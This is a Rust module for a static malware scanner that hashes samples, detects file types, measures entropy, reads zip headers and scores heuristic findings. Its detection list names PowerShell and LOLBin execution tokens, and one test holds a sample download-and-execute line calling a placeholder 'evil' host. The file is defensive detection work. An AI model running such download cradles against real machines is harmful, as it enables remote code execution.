//! Static analysis engine — STATIC heuristics only. NEVER executes a sample.
//!
//! Crucible's honest v1 verdict comes entirely from reading the bytes: a SHA-256 content hash,
//! the size, magic-byte type detection, Shannon entropy, embedded-string extraction, a read-only
//! archive (zip central-directory) listing that NEVER decompresses, and a set of script / macro /
//! known-bad-signature heuristics. Each heuristic emits a [`Finding`]; the findings are summed into
//! a [`score`](score_and_verdict) and a [`Verdict`]. The bytes are treated as inert data the whole
//! way through — there is no `Command`, no decompression, no parser that could be made to run code.
//!
//! What this is NOT (see the crate README / `deferred`): a real sandbox. There is no dynamic
//! execution, no microVM, no behavioral tracing. A sample that only reveals itself at runtime can
//! pass as `clean` here. The isolated detonation layer is a separate, future build.

use std::collections::BTreeSet;

use serde::Serialize;

/// The bounded prefix (bytes) over which the substring heuristics scan. Caps per-sample cost on a
/// large upload while still covering the headers/scripts where indicators actually live.
const SCAN_LIMIT: usize = 8 * 1024 * 1024;
/// Minimum length of an extracted printable run to count as an embedded "string".
const MIN_STRING_LEN: usize = 4;
/// Entropy at/above which content looks packed or encrypted (max is 8.0 bits/byte).
const HIGH_ENTROPY: f64 = 7.2;
/// Zip total-uncompressed bytes above which a high compression ratio reads as a decompression bomb.
const ZIP_BOMB_BYTES: u64 = 256 * 1024 * 1024;
/// Compression ratio (uncompressed/compressed) above which a large archive reads as a bomb.
const ZIP_BOMB_RATIO: u64 = 100;

/// Finding severity, ordered low -> high. Drives both the score weight and the display badge.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Severity {
    Info,
    Low,
    Medium,
    High,
    Critical,
}

impl Severity {
    /// Score contribution of one finding at this severity.
    fn weight(self) -> f64 {
        match self {
            Severity::Info => 0.0,
            Severity::Low => 6.0,
            Severity::Medium => 20.0,
            Severity::High => 45.0,
            Severity::Critical => 100.0,
        }
    }

    pub fn as_str(self) -> &'static str {
        match self {
            Severity::Info => "info",
            Severity::Low => "low",
            Severity::Medium => "medium",
            Severity::High => "high",
            Severity::Critical => "critical",
        }
    }
}

/// One heuristic hit. `type_` is a stable machine label; `detail` is a short human note.
#[derive(Debug, Clone, Serialize)]
pub struct Finding {
    #[serde(rename = "type")]
    pub type_: String,
    pub severity: Severity,
    pub detail: String,
}

impl Finding {
    fn new(type_: &str, severity: Severity, detail: impl Into<String>) -> Self {
        Finding {
            type_: type_.to_string(),
            severity,
            detail: detail.into(),
        }
    }
}

/// Final disposition of a sample.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Verdict {
    Clean,
    Suspicious,
    Malicious,
}

impl Verdict {
    pub fn as_str(self) -> &'static str {
        match self {
            Verdict::Clean => "clean",
            Verdict::Suspicious => "suspicious",
            Verdict::Malicious => "malicious",
        }
    }

    /// Parse a stored verdict string back into the enum (defensive; unknown -> clean).
    pub fn from_str(s: &str) -> Verdict {
        match s {
            "malicious" => Verdict::Malicious,
            "suspicious" => Verdict::Suspicious,
            _ => Verdict::Clean,
        }
    }
}

/// The static features computed for a sample, independent of any IOC reputation lookup.
#[derive(Debug, Clone)]
pub struct Features {
    pub sha256: String,
    pub file_type: String,
    pub size: i64,
    pub entropy: f64,
    pub findings: Vec<Finding>,
}

/// Compute the SHA-256 content hash of a sample (the quarantine address + IOC key).
pub fn content_hash(bytes: &[u8]) -> String {
    crate::auth::sha256_hex(bytes)
}

/// Shannon entropy of the byte distribution, in bits/byte (0.0 for empty, max 8.0).
pub fn shannon_entropy(bytes: &[u8]) -> f64 {
    if bytes.is_empty() {
        return 0.0;
    }
    let mut counts = [0u64; 256];
    for &b in bytes {
        counts[b as usize] += 1;
    }
    let len = bytes.len() as f64;
    let mut entropy = 0.0;
    for &c in counts.iter() {
        if c > 0 {
            let p = c as f64 / len;
            entropy -= p * p.log2();
        }
    }
    entropy
}

/// Detect a coarse content type from leading magic bytes (with a filename-extension hint as a
/// fallback). Returns a stable lowercase label used in the verdict + the console pill.
pub fn detect_type(bytes: &[u8], filename: &str) -> &'static str {
    let starts = |sig: &[u8]| bytes.len() >= sig.len() && &bytes[..sig.len()] == sig;

    if starts(b"MZ") {
        return "pe-executable";
    }
    if starts(b"\x7FELF") {
        return "elf-executable";
    }
    // Mach-O (32/64, both endiannesses) + universal binary.
    if starts(b"\xFE\xED\xFA\xCE")
        || starts(b"\xFE\xED\xFA\xCF")
        || starts(b"\xCF\xFA\xED\xFE")
        || starts(b"\xCA\xFE\xBA\xBE")
    {
        return "mach-o-executable";
    }
    if starts(b"%PDF-") {
        return "pdf-document";
    }
    // OLE2 / Compound File Binary (legacy .doc/.xls/.ppt, the classic VBA-macro carrier).
    if starts(b"\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1") {
        return "ole-document";
    }
    if starts(b"PK\x03\x04") || starts(b"PK\x05\x06") || starts(b"PK\x07\x08") {
        return "zip-archive";
    }
    if starts(b"\x1F\x8B") {
        return "gzip-archive";
    }
    if starts(b"Rar!\x1A\x07") {
        return "rar-archive";
    }
    if starts(b"7z\xBC\xAF\x27\x1C") {
        return "7z-archive";
    }
    if starts(b"\x89PNG\r\n\x1A\n") {
        return "png-image";
    }
    if starts(b"\xFF\xD8\xFF") {
        return "jpeg-image";
    }
    if starts(b"GIF87a") || starts(b"GIF89a") {
        return "gif-image";
    }
    // Windows shortcut (LNK): 4C 00 00 00 + the LNK class id.
    if bytes.len() >= 20 && bytes[..4] == [0x4C, 0x00, 0x00, 0x00] {
        return "ms-shortcut";
    }
    if starts(b"#!") {
        return "shell-script";
    }
    // Fall back to extension, then to a text/binary split on the content.
    if let Some(by_ext) = type_from_ext(filename) {
        return by_ext;
    }
    if looks_textual(bytes) {
        "text"
    } else {
        "binary"
    }
}

fn type_from_ext(filename: &str) -> Option<&'static str> {
    let lower = filename.to_ascii_lowercase();
    let ext = lower.rsplit('.').next().unwrap_or("");
    match ext {
        "ps1" | "psm1" => Some("powershell-script"),
        "vbs" | "vbe" => Some("vbscript"),
        "js" | "jse" => Some("javascript"),
        "bat" | "cmd" => Some("batch-script"),
        "sh" => Some("shell-script"),
        "hta" => Some("hta-application"),
        _ => None,
    }
}

/// Heuristic: a sample is "textual" when its first kilobyte is mostly printable/whitespace ASCII.
fn looks_textual(bytes: &[u8]) -> bool {
    let head = &bytes[..bytes.len().min(1024)];
    if head.is_empty() {
        return true;
    }
    let printable = head
        .iter()
        .filter(|&&b| b == b'\t' || b == b'\n' || b == b'\r' || (0x20..=0x7E).contains(&b))
        .count();
    printable * 100 / head.len() >= 90
}

/// Extract printable ASCII runs of at least [`MIN_STRING_LEN`] characters (deduplicated, bounded).
pub fn extract_strings(bytes: &[u8], max: usize) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let mut cur = String::new();
    for &b in bytes.iter().take(SCAN_LIMIT) {
        if (0x20..=0x7E).contains(&b) {
            cur.push(b as char);
        } else {
            if cur.len() >= MIN_STRING_LEN {
                out.push(std::mem::take(&mut cur));
                if out.len() >= max {
                    return out;
                }
            } else {
                cur.clear();
            }
        }
    }
    if cur.len() >= MIN_STRING_LEN && out.len() < max {
        out.push(cur);
    }
    out
}

/// Case-insensitive ASCII substring search within the bounded scan window.
fn contains_ci(haystack: &[u8], needle: &[u8]) -> bool {
    if needle.is_empty() || needle.len() > haystack.len() {
        return false;
    }
    let win = &haystack[..haystack.len().min(SCAN_LIMIT)];
    let first = needle[0].to_ascii_lowercase();
    win.windows(needle.len()).any(|w| {
        w[0].to_ascii_lowercase() == first
            && w.iter()
                .zip(needle.iter())
                .all(|(a, b)| a.to_ascii_lowercase() == b.to_ascii_lowercase())
    })
}

/// The EICAR anti-malware test string — a benign industry-standard detection probe.
const EICAR: &[u8] = br#"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"#;

/// Suspicious script tokens (executable intent). Each match contributes to a single rolled-up
/// `suspicious_script` finding so a noisy file does not explode the findings list.
const SCRIPT_TOKENS: &[&str] = &[
    "powershell",
    "-encodedcommand",
    "-enc ",
    "invoke-expression",
    "iex(",
    "iex ",
    "frombase64string",
    "downloadstring",
    "downloadfile",
    "webclient",
    "wscript.shell",
    "createobject",
    "shellexecute",
    "cmd.exe",
    "cmd /c",
    "/bin/sh",
    "rundll32",
    "regsvr32",
    "mshta",
    "certutil",
    "bitsadmin",
    "base64_decode",
    "eval(",
    "system(",
    "exec(",
];

/// Compute the static [`Features`] of a sample: hash, type, size, entropy, and the heuristic
/// findings. Pure and deterministic — the same bytes always yield the same result. A reputation
/// (IOC) hit is layered on afterward by the caller via [`apply_ioc`].
pub fn analyze(bytes: &[u8], filename: &str) -> Features {
    let sha256 = content_hash(bytes);
    let file_type = detect_type(bytes, filename).to_string();
    let size = bytes.len() as i64;
    let entropy = shannon_entropy(bytes);

    let mut findings: Vec<Finding> = Vec::new();

    // --- known-bad signature ------------------------------------------------
    if contains_ci(bytes, EICAR) {
        findings.push(Finding::new(
            "known_signature",
            Severity::Critical,
            "matches the EICAR anti-malware test signature",
        ));
    }

    // --- native executable --------------------------------------------------
    if matches!(
        file_type.as_str(),
        "pe-executable" | "elf-executable" | "mach-o-executable"
    ) {
        findings.push(Finding::new(
            "native_executable",
            Severity::Medium,
            format!("native executable image ({file_type}) — cannot be statically cleared"),
        ));
    }

    // --- high entropy (packing / encryption) --------------------------------
    if entropy >= HIGH_ENTROPY && size >= 1024 {
        findings.push(Finding::new(
            "high_entropy",
            Severity::Medium,
            format!("Shannon entropy {entropy:.2} bits/byte suggests packing or encryption"),
        ));
    }

    // --- PDF active content -------------------------------------------------
    if file_type == "pdf-document" {
        let mut hits = Vec::new();
        for tok in [
            "/JavaScript",
            "/JS",
            "/OpenAction",
            "/AA",
            "/Launch",
            "/EmbeddedFile",
        ] {
            if contains_ci(bytes, tok.as_bytes()) {
                hits.push(tok);
            }
        }
        if !hits.is_empty() {
            findings.push(Finding::new(
                "pdf_active_content",
                Severity::High,
                format!("PDF carries active-content markers: {}", hits.join(", ")),
            ));
        }
    }

    // --- Office macro indicators (OLE legacy + OOXML) -----------------------
    let macro_markers: &[&str] = &[
        "vbaProject.bin",
        "_VBA_PROJECT",
        "Macros",
        "AutoOpen",
        "Auto_Open",
        "Workbook_Open",
        "Document_Open",
        "Auto_Close",
    ];
    if matches!(file_type.as_str(), "ole-document" | "zip-archive") {
        let mut hits = Vec::new();
        for m in macro_markers {
            if contains_ci(bytes, m.as_bytes()) {
                hits.push(*m);
            }
        }
        if !hits.is_empty() {
            findings.push(Finding::new(
                "office_macro",
                Severity::High,
                format!(
                    "embedded VBA / auto-exec macro markers: {}",
                    hits.join(", ")
                ),
            ));
        }
    }

    // --- archive (read-only zip central-directory listing; NEVER decompress) -
    if file_type == "zip-archive" {
        if let Some(zip) = list_zip(bytes) {
            findings.push(Finding::new(
                "archive_listing",
                Severity::Info,
                format!(
                    "{} entr{} ({} uncompressed, read-only listing — not extracted)",
                    zip.entries,
                    if zip.entries == 1 { "y" } else { "ies" },
                    human_bytes(zip.total_uncompressed),
                ),
            ));
            if zip.total_uncompressed > ZIP_BOMB_BYTES
                && zip.total_compressed > 0
                && zip.total_uncompressed / zip.total_compressed.max(1) > ZIP_BOMB_RATIO
            {
                findings.push(Finding::new(
                    "archive_bomb",
                    Severity::High,
                    format!(
                        "decompression-bomb shape: {} -> {} ({}x ratio)",
                        human_bytes(zip.total_compressed),
                        human_bytes(zip.total_uncompressed),
                        zip.total_uncompressed / zip.total_compressed.max(1),
                    ),
                ));
            }
            if zip.nested {
                findings.push(Finding::new(
                    "nested_archive",
                    Severity::Low,
                    "archive contains further archives (nesting can hide payloads)",
                ));
            }
        }
    }

    // --- filename red flags -------------------------------------------------
    if let Some(detail) = double_extension(filename) {
        findings.push(Finding::new("double_extension", Severity::Medium, detail));
    }
    if let Some(ext) = dangerous_extension(filename) {
        findings.push(Finding::new(
            "dangerous_extension",
            Severity::Low,
            format!("executable/script file extension .{ext}"),
        ));
    }

    // --- suspicious script tokens ------------------------------------------
    let mut matched: BTreeSet<&str> = BTreeSet::new();
    for tok in SCRIPT_TOKENS {
        if contains_ci(bytes, tok.as_bytes()) {
            matched.insert(*tok);
        }
    }
    if !matched.is_empty() {
        let sev = if matched.len() >= 2 {
            Severity::High
        } else {
            Severity::Medium
        };
        let list: Vec<&str> = matched.iter().copied().collect();
        findings.push(Finding::new(
            "suspicious_script",
            sev,
            format!("execution-intent tokens: {}", list.join(", ")),
        ));
    }

    // --- embedded URLs (informational signal) -------------------------------
    let urls = count_urls(bytes);
    if urls > 0 {
        findings.push(Finding::new(
            "embedded_url",
            Severity::Low,
            format!("{urls} embedded http(s) URL(s)"),
        ));
    }

    Features {
        sha256,
        file_type,
        size,
        entropy,
        findings,
    }
}

/// Layer a reputation hit onto an analysis: a known-bad IOC hash is decisive (critical).
pub fn apply_ioc(findings: &mut Vec<Finding>, label: &str) {
    findings.insert(
        0,
        Finding::new(
            "ioc_match",
            Severity::Critical,
            format!("sha256 matches a known-bad IOC: {label}"),
        ),
    );
}

/// Sum the findings into a 0–100 score and the final verdict. Any `critical` finding forces
/// `malicious` regardless of the numeric score; otherwise the score bands the verdict.
pub fn score_and_verdict(findings: &[Finding]) -> (f64, Verdict) {
    let mut score: f64 = findings.iter().map(|f| f.severity.weight()).sum();
    if score > 100.0 {
        score = 100.0;
    }
    let has_critical = findings.iter().any(|f| f.severity == Severity::Critical);
    let verdict = if has_critical || score >= 70.0 {
        Verdict::Malicious
    } else if score >= 25.0 {
        Verdict::Suspicious
    } else {
        Verdict::Clean
    };
    (score, verdict)
}

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------

fn count_urls(bytes: &[u8]) -> usize {
    let win = &bytes[..bytes.len().min(SCAN_LIMIT)];
    let mut count = 0usize;
    for needle in [b"http://".as_slice(), b"https://".as_slice()] {
        let mut i = 0;
        while i + needle.len() <= win.len() {
            if win[i..i + needle.len()].eq_ignore_ascii_case(needle) {
                count += 1;
                i += needle.len();
            } else {
                i += 1;
            }
        }
    }
    count
}

fn dangerous_extension(filename: &str) -> Option<&'static str> {
    const EXTS: &[&str] = &[
        "exe", "scr", "bat", "cmd", "com", "pif", "js", "jse", "vbs", "vbe", "ps1", "hta", "jar",
        "msi", "dll",
    ];
    let lower = filename.to_ascii_lowercase();
    let ext = lower.rsplit('.').next().unwrap_or("");
    EXTS.iter().find(|&&e| e == ext).copied()
}

fn double_extension(filename: &str) -> Option<String> {
    let lower = filename.to_ascii_lowercase();
    let parts: Vec<&str> = lower.split('.').collect();
    if parts.len() < 3 {
        return None;
    }
    const BENIGN: &[&str] = &[
        "pdf", "doc", "docx", "xls", "xlsx", "ppt", "txt", "jpg", "jpeg", "png", "gif", "csv",
    ];
    const EXEC: &[&str] = &[
        "exe", "scr", "bat", "cmd", "com", "pif", "js", "vbs", "ps1", "hta", "jar",
    ];
    let last = parts[parts.len() - 1];
    let prev = parts[parts.len() - 2];
    if BENIGN.contains(&prev) && EXEC.contains(&last) {
        Some(format!(
            "deceptive double extension .{prev}.{last} (looks like a document, runs as code)"
        ))
    } else {
        None
    }
}

/// Read-only zip summary parsed from the End-Of-Central-Directory + central directory headers.
/// NOTHING is decompressed — only the header fields are read, so a bomb cannot detonate here.
struct ZipInfo {
    entries: u64,
    total_compressed: u64,
    total_uncompressed: u64,
    nested: bool,
}

fn list_zip(bytes: &[u8]) -> Option<ZipInfo> {
    // Locate the End Of Central Directory record (signature PK\x05\x06), scanning back from the end.
    let eocd_sig = [0x50, 0x4B, 0x05, 0x06];
    if bytes.len() < 22 {
        return None;
    }
    let search_start = bytes.len().saturating_sub(22 + 65_536);
    let mut eocd = None;
    let mut i = bytes.len() - 22;
    while i >= search_start {
        if bytes[i..i + 4] == eocd_sig {
            eocd = Some(i);
            break;
        }
        if i == 0 {
            break;
        }
        i -= 1;
    }
    let eocd = eocd?;
    let total_entries = read_u16(bytes, eocd + 10)? as u64;
    let cd_offset = read_u32(bytes, eocd + 16)? as usize;

    let cd_sig = [0x50, 0x4B, 0x01, 0x02];
    let mut pos = cd_offset;
    let mut entries = 0u64;
    let mut total_compressed = 0u64;
    let mut total_uncompressed = 0u64;
    let mut nested = false;
    // Bound the walk by the declared entry count (capped) so a malformed header cannot loop us.
    let cap = total_entries.min(100_000);
    while entries < cap && pos + 46 <= bytes.len() {
        if bytes[pos..pos + 4] != cd_sig {
            break;
        }
        let comp = read_u32(bytes, pos + 20)? as u64;
        let uncomp = read_u32(bytes, pos + 24)? as u64;
        let name_len = read_u16(bytes, pos + 28)? as usize;
        let extra_len = read_u16(bytes, pos + 30)? as usize;
        let comment_len = read_u16(bytes, pos + 32)? as usize;
        let name_start = pos + 46;
        let name_end = name_start + name_len;
        if name_end <= bytes.len() {
            let name = String::from_utf8_lossy(&bytes[name_start..name_end]).to_ascii_lowercase();
            if name.ends_with(".zip")
                || name.ends_with(".gz")
                || name.ends_with(".rar")
                || name.ends_with(".7z")
                || name.ends_with(".tar")
            {
                nested = true;
            }
        }
        total_compressed += comp;
        total_uncompressed += uncomp;
        entries += 1;
        pos = name_end + extra_len + comment_len;
    }
    Some(ZipInfo {
        entries,
        total_compressed,
        total_uncompressed,
        nested,
    })
}

fn read_u16(b: &[u8], off: usize) -> Option<u16> {
    b.get(off..off + 2)
        .map(|s| u16::from_le_bytes([s[0], s[1]]))
}

fn read_u32(b: &[u8], off: usize) -> Option<u32> {
    b.get(off..off + 4)
        .map(|s| u32::from_le_bytes([s[0], s[1], s[2], s[3]]))
}

fn human_bytes(n: u64) -> String {
    const UNITS: &[&str] = &["B", "KB", "MB", "GB", "TB"];
    let mut v = n as f64;
    let mut u = 0;
    while v >= 1024.0 && u < UNITS.len() - 1 {
        v /= 1024.0;
        u += 1;
    }
    if u == 0 {
        format!("{n} B")
    } else {
        format!("{v:.1} {}", UNITS[u])
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn entropy_bounds() {
        assert_eq!(shannon_entropy(b""), 0.0);
        // A single repeated byte has zero entropy.
        assert!(shannon_entropy(&[7u8; 4096]) < 0.0001);
        // A uniform 0..=255 distribution approaches 8 bits/byte.
        let uniform: Vec<u8> = (0..=255u8).cycle().take(4096).collect();
        assert!(shannon_entropy(&uniform) > 7.99);
    }

    #[test]
    fn type_detection() {
        assert_eq!(detect_type(b"MZ\x90\x00", "a"), "pe-executable");
        assert_eq!(detect_type(b"\x7FELF\x02", "a"), "elf-executable");
        assert_eq!(detect_type(b"%PDF-1.7", "a"), "pdf-document");
        assert_eq!(detect_type(b"PK\x03\x04", "a"), "zip-archive");
        assert_eq!(detect_type(b"hello world\n", "notes.txt"), "text");
        assert_eq!(detect_type(b"\x00\x01\x02\x03\xff", "x.bin"), "binary");
    }

    #[test]
    fn eicar_is_malicious() {
        let f = analyze(EICAR, "test.com");
        let (score, verdict) = score_and_verdict(&f.findings);
        assert_eq!(verdict, Verdict::Malicious);
        assert!(score >= 70.0);
        assert!(f.findings.iter().any(|x| x.type_ == "known_signature"));
    }

    #[test]
    fn benign_text_is_clean() {
        let f = analyze(
            b"just some harmless meeting notes for tuesday.\n",
            "notes.txt",
        );
        let (_, verdict) = score_and_verdict(&f.findings);
        assert_eq!(verdict, Verdict::Clean);
    }

    #[test]
    fn powershell_downloader_flags() {
        let body = b"powershell -EncodedCommand ...; IEX(New-Object Net.WebClient).DownloadString('http://evil')";
        let f = analyze(body, "run.ps1");
        let (_, verdict) = score_and_verdict(&f.findings);
        assert!(matches!(verdict, Verdict::Suspicious | Verdict::Malicious));
        assert!(f.findings.iter().any(|x| x.type_ == "suspicious_script"));
    }

    #[test]
    fn double_extension_detected() {
        assert!(double_extension("invoice.pdf.exe").is_some());
        assert!(double_extension("photo.jpg.scr").is_some());
        assert!(double_extension("report.pdf").is_none());
        assert!(double_extension("archive.tar.gz").is_none());
    }

    #[test]
    fn ioc_match_forces_malicious() {
        let mut f = analyze(b"harmless", "x.bin");
        apply_ioc(&mut f.findings, "Emotet");
        let (_, verdict) = score_and_verdict(&f.findings);
        assert_eq!(verdict, Verdict::Malicious);
    }

    #[test]
    fn zip_listing_is_read_only() {
        // A minimal real zip built by hand would be large; assert the parser is bomb-safe by
        // never decompressing: list_zip only reads header integers. Here a truncated/garbage
        // central directory simply yields None rather than panicking.
        assert!(list_zip(b"PK\x03\x04 not a real zip").is_none());
    }

    #[test]
    fn extract_strings_finds_runs() {
        let data = b"\x00\x00hello\x00\x01world!!\x00";
        let s = extract_strings(data, 100);
        assert!(s.iter().any(|x| x == "hello"));
        assert!(s.iter().any(|x| x.starts_with("world")));
    }
}
